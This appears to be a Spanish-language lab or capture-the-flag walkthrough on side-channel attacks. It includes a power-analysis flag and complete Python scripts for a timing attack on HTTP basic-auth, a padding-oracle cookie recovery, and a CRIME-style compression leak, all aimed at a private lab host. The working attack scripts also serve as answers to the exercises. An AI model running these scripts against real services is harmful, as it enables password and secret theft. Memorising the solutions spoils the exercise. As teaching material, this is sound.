# C3 - Side Channels

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

## 1. Power Attack

No necesita script: se leen los bits del diagrama SVG a mano y se agrupan de 8 en 8.
Resultado: `seclab{power attack}`

---

## 2. Timing Attack

Objetivo: Explotar diferencias de tiempo en la validación de contraseñas.

### Crear el script

```bash
cat > /tmp/timing.py << 'EOF'
import requests
import string

def main():
    possible_characters = list(string.ascii_lowercase + string.ascii_uppercase + string.digits)
    password = ""

    for _ in range(12):
        max_time = -1
        best_c = None

        for c in possible_characters:
            possible_password = password + c
            r = try_password(possible_password)

            if r.status_code != 401:
                print(possible_password)
                return

            t = r.elapsed.microseconds
            if t > max_time:
                best_c = c
                max_time = t

        password += best_c

    print(password)

def try_password(password: str):
    return requests.get("http://10.168.192.7:7138", auth=("admin", password))

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

```bash
python3 /tmp/timing.py
```

### Verificar la contraseña encontrada

Reemplazá `PASSWORD` por lo que imprimió `timing.py` (no es un valor fijo, lo calcula el script):

```bash
curl -u admin:PASSWORD http://10.168.192.7:7138
```

---

## 3. Padding Oracle Attack

### Crear el script

```bash
cat > /tmp/padding_oracle.py << 'EOF'
import binascii
import requests

BASE: str = "http://10.168.192.7:7195"

def get_q() -> tuple[bytes, bytearray]:
    r: requests.Response = requests.get(f"{BASE}/encrypt")
    r.raise_for_status()
    b: bytes = binascii.unhexlify(r.text.strip())
    nonce: bytes = b[:12]
    c_bytes: bytearray = bytearray(b[12:])
    return nonce, c_bytes

def get_oracle(nonce: bytes, c_bytes: bytearray) -> int:
    r: requests.Response = requests.get(f"{BASE}/verify", params={"q": (nonce + c_bytes).hex()})
    return r.status_code

def recover_cookie() -> bytes:
    nonce, c = get_q()
    rec: list[int] = [0] * 15
    t_prev: int = 0x01

    for k in range(1, 16):
        t: int = k + 1
        base: bytearray = bytearray(c)
        delta_all: int = t_prev ^ t
        for j in range(k):
            base[-1 - j] ^= delta_all
        idx: int = -1 - k
        for g in range(256):
            trial: bytearray = bytearray(base)
            trial[idx] ^= g ^ t
            s = get_oracle(nonce, trial)
            if s in (403, 200):
                rec[-k] = g
                c = trial
                t_prev = t
                break
        val: int = rec[-k]
        print(f"[{k:02d}/15] {chr(val)} (0x{val:02x})")
    return bytes(rec)

def get_flag(cookie: str) -> None:
    r: requests.Response = requests.get(f"{BASE}/flag", params={"q": cookie}, timeout=(3, 10))
    print("\n/flag ->", r.status_code, "->", r.text.strip())

def main() -> None:
    cookie: str = recover_cookie().decode("utf-8")
    print("-------------------------------")
    print("Cookie:", cookie)
    get_flag(cookie)

if __name__ == "__main__":
    main()
EOF
```

### Correrlo

```bash
python3 /tmp/padding_oracle.py
```

---

## 4. CRIME Attack

### Crear el script

```bash
cat > /tmp/crime.py << 'EOF'
import requests, string

URL = "http://10.168.192.7:7422"
ALPH = string.ascii_letters + string.digits + " -<>{}"
K = 8

def L(q):
    return int(requests.get(URL, params={"q": q}).headers["Content-Length"])

known = "seclab{"

while len(known) < 23:
    base = L(known * K)
    best = min((L((known + c) * K) - base, c) for c in ALPH if c not in known)[1]
    known += best
    print(known)
EOF
```

### Correrlo

```bash
python3 /tmp/crime.py
```
